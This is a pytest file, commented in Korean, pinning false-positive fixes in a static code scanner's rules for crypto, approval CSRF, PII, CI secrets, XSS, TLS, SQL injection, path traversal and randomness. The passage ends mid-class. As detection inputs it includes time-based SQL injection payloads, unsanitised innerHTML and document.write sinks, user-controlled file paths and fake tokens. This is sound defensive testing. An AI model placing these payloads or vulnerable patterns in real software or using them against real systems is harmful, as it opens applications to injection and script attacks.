"""
tests/test_rule_false_positives.py — 오탐 회귀 시험 (2026-12-17 전수 스캔에서 실측한 5대 결함)

배경
  `changgi` 저장소 239개를 NextSAST 로 전수 스캔했더니 22,562건이 나왔고, 실제 파일·줄을
  열어 확인한 결과 **도구 쪽 결함 5가지**가 드러났다(오탐 34% + 확정 오탐 30.7%).

  ① `ULTRA-KR-002`  — `DES\\s*\\(` 가 단어 경계 없이 `includes(` 안의 `des(` 에 매칭
  ② `ULTRA-GOV-004` — `sign` 이 design·signal·assign·signature 에, `결재`·`승인` 이 법령 설명문에 매칭
  ③ `ULTRA-PII-KR-005` — 계좌번호 정규식이 `z-index:2147483000` 같은 숫자열을 전부 계좌번호로 봄
  ④ `ULTRA-SC-002`  — GitHub Actions 의 **정답** 패턴 `${{ secrets.X }}` 를 유출로 판정
  ⑤ 언어 필터 미적용 — C/C++ 전용 `ULTRA-MEM-002` 가 `.mjs`/`.js` 의 `delete obj.prop` 에 적중

  이 파일은 결함마다 **오탐 0건**과 **실제 취약 샘플 탐지 유지**를 한 쌍으로 고정한다.
  (한쪽만 있으면 룰을 지워도, 룰을 전부 잡게 만들어도 초록이 된다.)
"""
import os
import sys

import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))


@pytest.fixture(scope="module")
def engine():
    from rules.world_class import get_ultra_engine
    return get_ultra_engine()


def ids(findings):
    return {f["rule_id"] for f in findings}


def scan(engine, code, language="python", filepath="sample.py"):
    return ids(engine.scan_text(code, language, filepath))


# ══ ① ULTRA-KR-002 — 금지 암호 알고리즘 (DES) ══════════════════════════════════
class TestKR002DesWordBoundary:
    def test_includes_is_not_des(self, engine):
        """includes( 안의 des( 는 DES 사용이 아니다 — 2026-12-17 accesscheck 실측 오탐."""
        code = 'if (!["input","select","textarea"].includes(el.tag)) continue;'
        assert "ULTRA-KR-002" not in scan(engine, code, "javascript", "a.js")

    def test_design_and_describe_are_not_des(self, engine):
        code = 'const design = describe(x); const designer = true;'
        assert "ULTRA-KR-002" not in scan(engine, code, "javascript", "a.js")

    def test_des_usage_is_still_detected_python(self, engine):
        code = 'from Crypto.Cipher import DES\nc = DES.new(key, DES.MODE_ECB)'
        assert "ULTRA-KR-002" in scan(engine, code, "python", "c.py")

    def test_des_usage_is_still_detected_java(self, engine):
        code = 'Cipher c = Cipher.getInstance("DES/ECB/PKCS5Padding");'
        assert "ULTRA-KR-002" in scan(engine, code, "java", "C.java")

    def test_des_usage_is_still_detected_csharp(self, engine):
        code = 'using (var des = DES.Create()) { var e = des.CreateEncryptor(); }'
        assert "ULTRA-KR-002" in scan(engine, code, "csharp", "C.cs")

    def test_3des_and_rc4_still_detected(self, engine):
        assert "ULTRA-KR-002" in scan(engine, 'Cipher c = Cipher.getInstance("DESede");',
                                      "java", "C.java")
        assert "ULTRA-KR-002" in scan(engine, 'rc4 = ARC4.new(key)', "python", "c.py")

    def test_lowercase_variable_names_are_not_algorithms(self, engine):
        """`rc2`(return code 변수)·음악 악보의 `"des"` 는 RC2/DES 사용이 아니다."""
        assert "ULTRA-KR-002" not in scan(engine, 'rc2 = subprocess.run(cmd).returncode',
                                          "python", "run.py")
        assert "ULTRA-KR-002" not in scan(engine, 'note = "des"', "python", "score.py")


# ══ ② ULTRA-GOV-004 — 전자결재 CSRF ═══════════════════════════════════════════
class TestGOV004CsrfWordBoundary:
    @pytest.mark.parametrize("code,lang", [
        ('axesNote: (p) => `signal total ${d1(p)}`,', "javascript"),
        ('const idx = list.findIndex(x => x.id); assign(a, b);', "javascript"),
        ('payload = jwt.decode(token, options={"verify_signature": False})', "python"),
        ('const styles = designSystem.tokens();', "javascript"),
    ])
    def test_signal_design_signature_are_not_csrf(self, engine, code, lang):
        assert "ULTRA-GOV-004" not in scan(engine, code, lang, "a.js")

    def test_korean_prose_about_approval_is_not_csrf(self, engine):
        """법령·안내문에 '결재'가 들어 있다고 CSRF 취약이 아니다."""
        code = ('{"desc": "공공 웹 화면의 HTML을 그대로 넣으면 여덟 신호가 …", '
                '"note": "전자결재 문서 보관 안내"}')
        assert "ULTRA-GOV-004" not in scan(engine, code, "json", "i18n.json")

    def test_comment_banner_is_not_csrf(self, engine):
        code = '# ─── Shadow AI: 비승인 SDK ────────────────────────────'
        assert "ULTRA-GOV-004" not in scan(engine, code, "python", "s.py")

    def test_promise_reject_is_not_csrf(self, engine):
        """JS Promise 의 reject(/rejects( 는 결재 반려가 아니다(2차 재스캔에서 실측)."""
        code = 'new Promise((resolve, reject) => { reject(new Error("x")); });'
        assert "ULTRA-GOV-004" not in scan(engine, code, "javascript", "sandbox.js")
        assert "ULTRA-GOV-004" not in scan(engine, 'expect(fn()).rejects.toThrow();',
                                          "javascript", "a.test.mjs")

    def test_approve_route_in_html_form_is_detected(self, engine):
        assert "ULTRA-GOV-004" in scan(engine, '<form action="/approve" method="post">',
                                       "python", "t.html.py")

    def test_js_approval_handler_is_detected(self, engine):
        code = 'const approveDocument = async (req, res) => { res.json({ok: true}); };'
        assert "ULTRA-GOV-004" in scan(engine, code, "javascript", "routes.js")

    def test_sign_off_label_is_not_csrf(self, engine):
        """UI 라벨·문서에 쓰는 'sign-off' 는 결재 서명 코드가 아니다(3차 재스캔 실측)."""
        assert "ULTRA-GOV-004" not in scan(engine, 'const label = "Sign-off";', "javascript", "a.js")
        assert "ULTRA-GOV-004" not in scan(engine, 'sign-off pending review', "javascript", "a.js")

    def test_sign_off_call_is_detected(self, engine):
        assert "ULTRA-GOV-004" in scan(engine, 'sign_off(document_id)', "python", "views.py")

    def test_state_variable_is_not_csrf(self, engine):
        """`const approved = true` 같은 상태 변수와 `승인 요청` UI 문구는 결재 코드가 아니다."""
        assert "ULTRA-GOV-004" not in scan(engine, 'const approved = true;', "javascript", "a.js")
        assert "ULTRA-GOV-004" not in scan(engine, 'const rejected = rows.filter(x => x.no);',
                                          "javascript", "a.js")
        assert "ULTRA-GOV-004" not in scan(engine, 'notify("승인 요청이 도착했습니다")',
                                          "javascript", "a.js")

    def test_approve_route_without_csrf_is_detected(self, engine):
        code = '@PostMapping("/approve")\npublic String approve(HttpServletRequest req) { return "ok"; }'
        assert "ULTRA-GOV-004" in scan(engine, code, "java", "ApprovalController.java")

    def test_approve_handler_is_detected(self, engine):
        assert "ULTRA-GOV-004" in scan(engine, "def approve_request(request):\n    return ok()",
                                       "python", "views.py")

    def test_korean_approval_endpoint_is_detected(self, engine):
        # 라벨이 주석이 아니라 코드(경로 상수)에 있어도 한국어 결재 엔드포인트로 잡혀야 한다.
        # (2026-12-17 6차: 주석을 건너뛰게 되면서 주석만으로 잡히던 옛 시험을 고쳤다)
        code = 'ROUTES = {"결재 승인 API": "/approval"}\n@app.post("/approval")\ndef handler(request):\n    return ok()'
        assert "ULTRA-GOV-004" in scan(engine, code, "python", "views.py")

    def test_plain_function_named_approve_is_not_a_route(self, engine):
        """`def approve(` 만 있는 함수 정의는 결재 엔드포인트가 아니다(vex_manager 실측)."""
        code = 'def approve(self, request_id):\n    self.records[request_id].status = "ok"'
        assert "ULTRA-GOV-004" not in scan(engine, code, "python", "vex/vex_manager.py")


# ══ ③ ULTRA-PII-KR-005 — 계좌번호 ═════════════════════════════════════════════
class TestPIIKR005AccountNumber:
    @pytest.mark.parametrize("code,lang", [
        ("'.ls[data-placed=\"float\"]{position:fixed;z-index:2147483000;'", "javascript"),
        ('phone: "555 0100 200",', "javascript"),
        ('"id": "fb-1771030258664-su1r",', "json"),
        ('CMD ["node", "--inspect=0.0.0.0:9229"]  # 8080 5005 9229', "dockerfile"),
        ('const width = 2147483000;', "javascript"),
        ('print(f"{count:08d}")', "python"),
    ])
    def test_numbers_are_not_accounts(self, engine, code, lang):
        assert "ULTRA-PII-KR-005" not in scan(engine, code, lang, "a.js")

    def test_keyword_account_number_is_detected(self, engine):
        code = 'account_number = "110-1234-5678-90"'
        assert "ULTRA-PII-KR-005" in scan(engine, code, "python", "bank.py")

    def test_korean_account_number_is_detected(self, engine):
        code = '계좌번호 = "110-123-456789"'
        assert "ULTRA-PII-KR-005" in scan(engine, code, "python", "bank.py")

    def test_quoted_account_number_is_detected(self, engine):
        code = 'const acct = "1002-345-678901";'
        assert "ULTRA-PII-KR-005" in scan(engine, code, "javascript", "bank.js")

    def test_phone_number_is_not_counted_as_account(self, engine):
        assert "ULTRA-PII-KR-005" not in scan(engine, 'tel = "010-1234-5678"', "python", "a.py")
        assert "ULTRA-PII-KR-005" not in scan(engine, 'tel = "031-730-8873"', "python", "a.py")
        assert "ULTRA-PII-KR-005" not in scan(engine, 'tel = "02-000-0000"', "python", "a.py")

    def test_card_number_is_not_counted_as_account(self, engine):
        assert "ULTRA-PII-KR-005" not in scan(engine, 'card = "1234-5678-9012-3456"',
                                              "javascript", "a.js")

    def test_iso_date_is_not_an_account(self, engine):
        assert "ULTRA-PII-KR-005" not in scan(engine, 'd = "2026-12-17"', "python", "a.py")

    def test_bank_filename_is_not_an_account(self, engine):
        """`국민은행_2026-11` 같은 파일명은 계좌번호가 아니다(3차 재스캔 실측)."""
        assert "ULTRA-PII-KR-005" not in scan(engine, 'f = "국민은행_2026-11"', "python", "a.py")
        assert "ULTRA-PII-KR-005" in scan(engine, '국민은행 110-123-456789', "python", "a.py")


# ══ ④ ULTRA-SC-002 — CI/CD 시크릿 ═════════════════════════════════════════════
class TestSC002CiSecret:
    def test_github_actions_secret_reference_is_correct_pattern(self, engine):
        """`${{ secrets.X }}` 는 하드코딩이 아니라 정답 패턴이다(2026-12-17 확정 오탐)."""
        code = ('jobs:\n  deploy:\n    steps:\n      - name: vercel\n'
                '        env:\n          VERCEL_TOKEN: ${{ secrets.VERCEL_TOKEN }}\n'
                '          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n')
        assert "ULTRA-SC-002" not in scan(engine, code, "yaml", ".github/workflows/ci.yml")

    def test_python_secrets_module_is_not_a_leak(self, engine):
        code = 'import secrets\ntoken = secrets.token_hex(32)'
        assert "ULTRA-SC-002" not in scan(engine, code, "python", "app.py")

    def test_env_var_reference_is_not_a_leak(self, engine):
        code = '        run: vercel pull --yes --token="$VERCEL_TOKEN"'
        assert "ULTRA-SC-002" not in scan(engine, code, "yaml", "deploy.yml")

    def test_literal_ci_secret_is_detected(self, engine):
        code = '        env:\n          GITHUB_TOKEN: "ghp_ABCDEF1234567890ABCDEF1234567890ABC"'
        assert "ULTRA-SC-002" in scan(engine, code, "yaml", ".github/workflows/ci.yml")

    def test_literal_token_in_yaml_is_detected(self, engine):
        code = '        with:\n          gemini_api_token: "AIzaSyFAKEKEY1234567890abcdefgh"'
        assert "ULTRA-SC-002" in scan(engine, code, "yaml", "deploy.yml")


# ══ ⑤ 언어 필터 — 룰은 자기 언어에서만 돈다 ═══════════════════════════════════
class TestLanguageFilter:
    def test_cpp_only_rule_not_applied_to_javascript(self, engine):
        """C/C++ 전용 ULTRA-MEM-002(Use-After-Free)가 JS `delete obj.prop` 에 적중했다."""
        code = 'delete served.actions;\nserved.next = true;'
        assert "ULTRA-MEM-002" not in scan(engine, code, "javascript", "linking.test.mjs")

    def test_cpp_only_rule_not_applied_to_mjs_file(self, engine, tmp_path):
        f = tmp_path / "linking.test.mjs"
        f.write_text('delete served.actions;\nserved.next = true;\n')
        assert "ULTRA-MEM-002" not in ids(engine.scan_file(str(f)))

    def test_still_detected_in_c(self, engine, tmp_path):
        f = tmp_path / "heap.c"
        f.write_text("free(buf);\nnode->next = NULL;\n")
        assert "ULTRA-MEM-002" in ids(engine.scan_file(str(f)))

    def test_still_detected_in_cpp(self, engine, tmp_path):
        f = tmp_path / "heap.cpp"
        f.write_text("delete obj;\nobj.value = 1;\n")
        assert "ULTRA-MEM-002" in ids(engine.scan_file(str(f)))

    @pytest.mark.parametrize("ext,expected", [
        ("a.js", "javascript"), ("a.mjs", "javascript"), ("a.ts", "javascript"),
        ("a.tsx", "javascript"), ("a.cc", "cpp"), ("a.hpp", "cpp"),
        ("a.cpp", "cpp"), ("Dockerfile", "dockerfile"), ("a.py", "python"),
        ("a.yml", "yaml"), ("a.json", "json"), ("a.c", "c"), ("a.cs", "csharp"),
    ])
    def test_language_detection(self, engine, ext, expected):
        assert engine._detect_language("/tmp/project/" + ext) == expected

    def test_rules_for_excludes_other_languages(self, engine):
        js_rules = {r.id for r in engine.rules_for("javascript")}
        cpp_rules = {r.id for r in engine.rules_for("cpp")}
        python_rules = {r.id for r in engine.rules_for("python")}
        assert "ULTRA-MEM-002" not in js_rules          # C/C++ 전용
        assert "ULTRA-MEM-002" in cpp_rules
        assert "ULTRA-MEM-002" not in python_rules
        # 언어 무관(generic) 룰은 모든 언어에 남는다
        assert "ULTRA-MEM-002" not in {r.id for r in engine.rules_for("text")}

    def test_rule_index_has_no_generic_leak(self, engine):
        """`_by_lang` 에 모든 룰이 'generic' 으로 복제되어 있지 않아야 한다."""
        assert "generic" not in engine._by_lang
        assert len(engine._any_lang) < len(engine.rules)


# ══ 추가로 손본 오탐 — AUTH-001(환경변수 참조) · TLS-002(XML 네임스페이스) ═══════
class TestAdditionalFalsePositives:
    def test_auth001_ignores_env_reference(self, engine):
        code = '        run: vercel pull --yes --environment=production --token="$VERCEL_TOKEN"'
        assert "ULTRA-AUTH-001" not in scan(engine, code, "python", "deploy.py")
        code2 = 'API_KEY = os.environ["API_KEY"]\ntoken = "$TOKEN"'
        assert "ULTRA-AUTH-001" not in scan(engine, code2, "python", "deploy.py")

    def test_auth001_still_detects_literal(self, engine):
        assert "ULTRA-AUTH-001" in scan(engine, 'password = "hunter2hunter2"', "python", "a.py")

    def test_tls002_ignores_xml_namespace(self, engine):
        code = '<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">'
        assert "ULTRA-TLS-002" not in scan(engine, code, "text", "sitemap.xml")
        svg = '<svg xmlns="http://www.w3.org/2000/svg"></svg>'
        assert "ULTRA-TLS-002" not in scan(engine, svg, "python", "make_og.py")

    def test_tls002_still_detects_plaintext_endpoint(self, engine):
        code = 'r = requests.get("http://api.example.com/v1/users")'
        assert "ULTRA-TLS-002" in scan(engine, code, "python", "api.py")


# ══════════════════════════════════════════════════════════════════════════════
# 2차 패치(2026-12-17-after2) — 1차 패치 뒤 재스캔에 남은 오탐
#   A. XSS   `innerHTML = ""`(초기화)·정적 상수 리터럴
#   B. TLS   IIIF `@context`·CC 라이선스 URL, `listen(` 만으로 평문 서버 판정
#   C. SQLi  `time.sleep(1)`·`Benchmark(` — SQL 문맥 없음
#   D. PII   문서번호(월 00)·쉼표 숫자열
#   E. 경로  `open(args.json)`(argparse) · 테스트의 assert · env 참조 값
# 각 결함은 (오탐 0건 + 실제 탐지 유지)을 쌍으로 고정한다. 엔진은 L1(rule_set)과
# Ultra 를 둘 다 쓴다 — XSS·경로·로그는 L1, TLS·SQLi·PII 는 Ultra 룰이다.
# ══════════════════════════════════════════════════════════════════════════════
@pytest.fixture(scope="module")
def l1():
    from scanner.hybrid_runner import L1Engine
    return L1Engine()


def l1_ids(l1, code, filepath="app.py", language="python"):
    return {f.rule_id for f in l1.analyze(filepath, code, language)}


class TestXssEmptyInitAndStaticLiteral:
    """A. KR-GOV-KISA-1-04-XSS-001 — 3,236건의 60%가 `innerHTML = \"\"` 초기화였다."""

    XSS = "KR-GOV-KISA-1-04-XSS-001"

    @pytest.mark.parametrize("code", [
        '$("#ident-table tbody").innerHTML = "";',
        "box.innerHTML = '';",
        'box.innerHTML =""',
        'row.outerHTML = "";',
        'box.innerHTML = ` `;',
        'box.innerHTML = "<p>고정 안내문</p>";',
        'box.innerHTML = `<p>고정 안내문</p>`;',
        'li.innerHTML = "<span class=\\"badge\\"></span>";',
    ])
    def test_initialization_and_static_literals_are_not_xss(self, l1, code):
        assert self.XSS not in l1_ids(l1, code, "a.js", "javascript")

    def test_empty_value_on_next_line_is_not_xss(self, l1):
        code = 'for (const id of ids) $(id).innerHTML =\n    "";'
        assert self.XSS not in l1_ids(l1, code, "a.js", "javascript")

    def test_template_literal_initialization_is_not_xss(self, l1):
        code = 'box.innerHTML = ``;'
        assert self.XSS not in l1_ids(l1, code, "a.js", "javascript")

    @pytest.mark.parametrize("code", [
        'el.innerHTML = t;',                                   # 변수
        'box.innerHTML = rows.map(r => `<tr>${r}</tr>`).join("");',   # 표현식
        'li.innerHTML = `<b>${esc(name)}</b>`;',                # 템플릿 보간
        "box.innerHTML = '<b>' + name + '</b>';",               # 문자열 결합
        'w.document.write(htmlDoc(d));',                        # 함수 결과
        'w.document.write("<!DOCTYPE html>" + body);',           # 결합
        'root.insertAdjacentHTML("beforeend", modalHtml);',      # 살균 안 된 값
    ])
    def test_dynamic_values_are_still_xss(self, l1, code):
        assert self.XSS in l1_ids(l1, code, "a.js", "javascript")

    def test_dynamic_value_on_next_line_is_still_xss(self, l1):
        code = 'box.innerHTML =\n    "<p>" + user.name + "</p>";'
        assert self.XSS in l1_ids(l1, code, "a.js", "javascript")

    def test_python_mark_safe_is_still_reported(self, l1):
        code = 'from markupsafe import Markup\nout = Markup(user_html)'
        assert self.XSS in l1_ids(l1, code, "views.py", "python")


class TestTlsPlaintextMetadata:
    """B. ULTRA-TLS-002 — 잔여 1,884건 중 1,600여 건이 이름공간·라이선스·기록 데이터 URL."""

    @pytest.mark.parametrize("code,lang", [
        ('{"@context": "http://iiif.io/api/presentation/3/context.json"}', "json"),
        ('{"rights": "http://rightsstatements.org/vocab/InC/1.0/"}', "json"),
        ('"license": "http://creativecommons.org/licenses/by/4.0/"', "json"),
        ('<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">', "xml"),
        ('app.listen(3000);', "javascript"),
        ('server.listen(port, () => {});', "javascript"),
    ])
    def test_namespace_and_license_urls_are_not_plaintext(self, engine, code, lang):
        assert "ULTRA-TLS-002" not in scan(engine, code, lang, "m.json")

    @pytest.mark.parametrize("code,lang", [
        ('r = requests.get("http://api.example.com/v1/users")', "python"),
        ('endpoint = "http://legacy.internal:8080/api"', "python"),
        ('fetch("http://10.0.0.5:8000/collect")', "javascript"),
        ('http.createServer((req, res) => res.end("ok"));', "javascript"),
        ('app.run(host="0.0.0.0", ssl_context=None)', "python"),
    ])
    def test_plaintext_endpoints_are_still_detected(self, engine, code, lang):
        assert "ULTRA-TLS-002" in scan(engine, code, lang, "api.py")


class TestSqliTimeDelayContext:
    """C. ULTRA-SQLI-002 — `sleep(200)`·`Benchmark(` 는 SQL 문맥 없이 잡혔다."""

    @pytest.mark.parametrize("code,lang", [
        ("time.sleep(1)", "python"),
        ("await sleep(200);", "javascript"),
        ("const b = new Benchmark();", "javascript"),
        ("benchmark (label)", "javascript"),
        ("sleep(30)", "python"),
    ])
    def test_plain_sleep_and_benchmark_are_not_sqli(self, engine, code, lang):
        assert "ULTRA-SQLI-002" not in scan(engine, code, lang, "a.py")

    @pytest.mark.parametrize("code,lang", [
        ('q = "SELECT * FROM users WHERE id=1 AND SLEEP(5)"', "python"),
        ("SQL = 'SELECT 1 WHERE 1=1 AND pg_sleep(5)'", "python"),
        ('db.execute("WAITFOR DELAY \'0:0:5\'")', "python"),
        ("SELECT * FROM t WHERE id=1 OR BENCHMARK(1000000,MD5('a'))", "python"),
    ])
    def test_time_based_sqli_is_still_detected(self, engine, code, lang):
        assert "ULTRA-SQLI-002" in scan(engine, code, lang, "q.sql")


class TestKrPiiFormat:
    """D. PII — 13자리 문서번호(월 00)와 쉼표 숫자열."""

    @pytest.mark.parametrize("code", [
        'barcode = "2100000273138"',      # 월 00
        '"2000000095767"',                # 월 00
        'x = "3013232232323"',            # 월 13
        'cost = "010000,3851"',           # PII-004 쉼표
    ])
    def test_malformed_numbers_are_not_pii(self, engine, code):
        found = scan(engine, code, "python", "a.py")
        assert "ULTRA-PII-KR-001" not in found and "ULTRA-PII-KR-004" not in found

    @pytest.mark.parametrize("code", [
        'jumin = "900101-1234567"',
        'x = "9001011234567"',
        '주민등록번호 = "800101-2345678"',
    ])
    def test_valid_rrn_is_still_detected(self, engine, code):
        assert "ULTRA-PII-KR-001" in scan(engine, code, "python", "a.py")

    @pytest.mark.parametrize("code", [
        'tel = "010-8311-8004"',
        'tel = "(010) 1234-5678"',
        'tel = "011-222-3333"',
        'phone = "01012345678"',
    ])
    def test_real_mobile_numbers_are_still_detected(self, engine, code):
        assert "ULTRA-PII-KR-004" in scan(engine, code, "python", "a.py")

    def test_ultra_findings_keep_full_line_content(self, engine):
        """line_content 미보존 — Ultra findings 도 줄 전문을 남긴다(1차 검토 비용)."""
        code = 'bank = 1\naccount_number = "110-1234-5678-90"  # 계좌 예시\n'
        rows = [f for f in engine.scan_text(code, "python", "bank.py")
                if f["rule_id"] == "ULTRA-PII-KR-005"]
        assert rows and "account_number" in rows[0]["line_content"]
        assert rows[0]["line_content"].strip() == 'account_number = "110-1234-5678-90"  # 계좌 예시'


class TestPathAndContextFilters:
    """E. 경로·문맥 — argparse 경로, 테스트의 assert, 환경변수 참조."""

    def test_argparse_path_is_not_traversal(self, l1):
        code = 'with open(args.json, "w", encoding="utf-8") as fh:\n    pass'
        assert "KR-GOV-KISA-1-03-PATH-001" not in l1_ids(l1, code, "gen.py")

    def test_request_path_is_traversal(self, l1):
        code = 'open(request.args["file"])'
        assert "KR-GOV-KISA-1-03-PATH-001" in l1_ids(l1, code, "views.py")

    def test_js_express_query_is_traversal(self, l1):
        code = 'res.sendFile(req.query.name)'
        assert "KR-GOV-KISA-1-03-PATH-001" in l1_ids(l1, code, "server.js", "javascript")

    @pytest.mark.parametrize("path", [
        "tests/test_core.py", "pkg/test_core.py", "a/test_x.py", "__tests__/a.py",
        "tests/e2e/test_flow.py",
    ])
    def test_assert_in_tests_is_not_reported(self, l1, path):
        code = 'assert safe(x) == "y", "실패"\nassert a in t'
        assert "KR-GOV-KISA-4-03-ASSERT" not in l1_ids(l1, code, path)

    @pytest.mark.parametrize("path", ["app.py", "scripts/run.py", "tools/build.py"])
    def test_assert_in_production_is_still_reported(self, l1, path):
        assert "KR-GOV-KISA-4-03-ASSERT" in l1_ids(l1, "assert user.is_admin\n", path)

    def test_env_reference_is_not_hardcoded_secret(self, l1):
        code = 'run: vercel pull --yes --token="$VERCEL_TOKEN"'
        assert "KR-GOV-KISA-2-05-PLAINTEXT-001" not in l1_ids(l1, code, "ci.yml", "iac")

    def test_literal_password_is_still_reported(self, l1):
        code = 'password = "hunter2hunter2"'
        assert "KR-GOV-KISA-2-05-PLAINTEXT-001" in l1_ids(l1, code, "app.py")

    def test_object_keys_in_log_is_not_pii_log(self, l1):
        code = 'console.log(`문서 ${Object.keys(cite).length}건`);'
        assert "KR-GOV-KISA-LOG-PII-001" not in l1_ids(l1, code, "a.js", "javascript")

    def test_token_in_log_is_still_reported(self, l1):
        code = 'console.log("user token", token)'
        assert "KR-GOV-KISA-LOG-PII-001" in l1_ids(l1, code, "a.js", "javascript")


# ══════════════════════════════════════════════════════════════════════════════
# 3차 패치(2026-12-17-after3) — 살균 래퍼 · 빈 catch · 난수 문맥 · TOCTOU · 룰 배선
#   F. XSS   `innerHTML = trustedHtml(html)` — 이미 살균된 값 187건
#   G. EXCEPT 빈 `catch (e) {}` 214건 → 정보성(INFO). 탐지는 유지
#   H. RAND  `Math.random()` 208건 — 예약코드·토큰만 HIGH, 애니메이션·시드는 LOW
#   I. TOCTOU 빌드 스크립트의 `os.path.exists(` + 읽기용 `open(`
#   J. 배선  `rules.rule_set.RULE_SET` 에 171룰을 넣어도 L1 이 66룰로 돌던 문제
# ══════════════════════════════════════════════════════════════════════════════
class TestXssSanitizerWrapper:
    """F. KR-GOV-KISA-1-04-XSS-001 — 이스케이프·살균 래퍼를 거친 값은 XSS 가 아니다.

    `trustedHtml(...)` 은 **제외하지 않는다** — 이스케이프가 아니라 문자열을 그대로 돌려주는
    Trusted Types 정책이라(`createHTML: (html) => html`) 사용자 입력이면 진정한 XSS 다
    (창기님 결정 (b), 2026-12-17).
    """

    XSS = "KR-GOV-KISA-1-04-XSS-001"

    @pytest.mark.parametrize("code", [
        'li.innerHTML = escapeHtml(user.name);',
        'card.innerHTML = escapeHTML(html + tail);',
        'box.innerHTML = DOMPurify.sanitize(dirty);',
        'box.innerHTML = sanitizeHtml(raw);',
        'w.document.write(escapeHtml(html));',
        'el.outerHTML = escHtml(tpl);',
        'box.innerHTML = htmlEncode(payload);',
    ])
    def test_escaped_values_are_not_xss(self, l1, code):
        assert self.XSS not in l1_ids(l1, code, "a.js", "javascript")

    def test_escaped_value_on_next_line_is_not_xss(self, l1):
        code = 'box.innerHTML =\n    escapeHtml(panel);'
        assert self.XSS not in l1_ids(l1, code, "a.js", "javascript")

    @pytest.mark.parametrize("code", [
        'li.innerHTML = `<b>${name}</b>`;',          # 살균 안 된 보간
        'box.innerHTML = html;',                      # 살균 안 된 변수
        'box.innerHTML = "<b>" + name + "</b>";',
        'box.innerHTML = escapeHtml;',                # 호출이 아니라 참조
        'template.innerHTML = trustedHtml(html);',    # Trusted Types 정책은 이스케이프가 아니다
        'slot.innerHTML = trustedHtml(`<b>${name}</b>`);',
        'root.insertAdjacentHTML("beforeend", trustedHtml(modalHtml));',
    ])
    def test_unwrapped_values_are_still_xss(self, l1, code):
        assert self.XSS in l1_ids(l1, code, "a.js", "javascript")

    def test_trusted_html_is_not_treated_as_escaper(self, l1):
        """결정 (b) 고정 — `trustedHtml` 는 제외 목록에 없다."""
        from rules import match_filters
        assert not match_filters._SANITIZER_CALL.match("trustedHtml(html)")
        assert match_filters._SANITIZER_CALL.match("escapeHtml(html)")

    def test_member_sanitizer_still_excluded(self, l1):
        code = 'box.innerHTML = DOMPurify.sanitize(raw, {RETURN_TRUSTED_TYPE: true});'
        assert self.XSS not in l1_ids(l1, code, "a.js", "javascript")


class TestEmptyCatchIsInformational:
    """G. KR-GOV-KISA-4-03-EXCEPT-001 — 빈 catch 는 정보성. 탐지 자체는 유지한다."""

    EXCEPT = "KR-GOV-KISA-4-03-EXCEPT-001"

    def _rows(self, l1, code, path, lang):
        return [f for f in l1.analyze(path, code, lang) if f.rule_id == self.EXCEPT]

    @pytest.mark.parametrize("code,path,lang", [
        ('ready.catch(() => {});', "a.js", "javascript"),
        ("try { go(); } catch (e) {}", "a.js", "javascript"),
        ("try { go(); } catch (Exception e) { }", "A.java", "java"),
    ])
    def test_empty_catch_is_reported_as_info(self, l1, code, path, lang):
        rows = self._rows(l1, code, path, lang)
        assert rows, "빈 catch 는 여전히 보고돼야 한다(심각도만 내린다)"
        assert rows[0].severity == "INFO"

    def test_empty_catch_rule_default_severity_is_info(self):
        """룰 기본값도 INFO — `run_org_scan.py` 의 위험 점수 가중치가 INFO=0 이다."""
        from rules.rule_set import RULE_SET
        rule = [r for r in RULE_SET if r["id"] == self.EXCEPT][0]
        assert rule["severity"] == "INFO"


class TestRandomContextSeverity:
    """H. KR-GOV-KISA-2-09-RAND-001 — 자리로 심각도를 가른다."""

    RAND = "KR-GOV-KISA-2-09-RAND-001"

    def _sev(self, l1, code, path="app.js", lang="javascript"):
        rows = [f for f in l1.analyze(path, code, lang) if f.rule_id == self.RAND]
        assert rows, f"난수 사용은 여전히 보고돼야 한다: {code!r}"
        return rows[0].severity

    @pytest.mark.parametrize("code", [
        'const hue = Math.floor(Math.random() * 360);',
        'style={{ height: `${20 + Math.random() * 60}%` }}',
        'confetti.push({ x: canvas.width / 2 + (Math.random() - 0.5) * 200 });',
        'articles.sort(() => Math.random() - 0.5);',
        'const j = Math.floor(Math.random() * (i + 1));',
    ])
    def test_non_security_random_is_low(self, l1, code):
        assert self._sev(l1, code) == "LOW"

    def test_seeded_python_random_is_low(self, l1):
        assert self._sev(l1, 'rnd = random.Random(seed)', "cover.py", "python") == "LOW"
        assert self._sev(l1, "random.shuffle(questions)", "quiz.py", "python") == "LOW"

    @pytest.mark.parametrize("code", [
        'const code = "C" + today.slice(2) + "-" + Math.random().toString(36).slice(2, 6);',
        'token = Math.random().toString(36).slice(2);',
        'this._sid = sessionStorage.getItem("sid") || Math.random().toString(36).slice(2, 10);',
        'if (typeof source?.getRandomValues !== "function") return Math.floor(Math.random() * limit);',
    ])
    def test_security_context_random_is_high(self, l1, code):
        assert self._sev(l1, code) == "HIGH"

    def test_reservation_code_block_is_high(self, l1):
        """값이 만드는 줄에는 키워드가 없어도, 앞줄(함수 이름)로 자리를 알아본다."""
        code = ("function reservationCode() {\n"
                "  let code = '';\n"
                "  while (code.length < 7) code += letters[Math.floor(Math.random() * letters.length)];\n"
                "  return code;\n"
                "}")
        assert self._sev(l1, code) == "HIGH"

    def test_ultra_crypto_006_uses_same_context(self, engine):
        assert "ULTRA-CRYPTO-006" in scan(engine, 'hue = Math.random() * 360', "javascript", "ui.js")
        rows = engine.scan_text('hue = Math.random() * 360', "javascript", "ui.js")
        assert [r for r in rows if r["rule_id"] == "ULTRA-CRYPTO-006"][0]["severity"] == "LOW"


class TestToctouFilePattern:
    """I. ULTRA-BL-002 — `os.path.exists(` 뒤 `open(` 는 읽기·빌드 스크립트에서 위험이 아니다."""

    BL = "ULTRA-BL-002"

    def test_read_after_exists_is_not_toctou(self, engine):
        code = "if os.path.exists(cp):\n    data = open(cp, encoding='utf-8').read()"
        assert self.BL not in scan(engine, code, "python", "build.py")

    def test_write_build_artifact_is_not_toctou(self, engine):
        code = "if os.path.exists(out):\n    shutil.copy2(out, dst)"
        assert self.BL not in scan(engine, code, "python", "pipeline.py")

    def test_balance_check_then_update_is_still_detected(self, engine):
        code = "if user.balance >= amount:\n    user.balance -= amount"
        assert self.BL in scan(engine, code, "python", "pay.py")

    def test_temp_file_write_after_exists_is_still_detected(self, engine):
        code = "if os.path.exists(tmp):\n    open(tmp, 'w').write(payload)"
        assert self.BL in scan(engine, code, "python", "worker.py")


class TestL1RuleWiring:
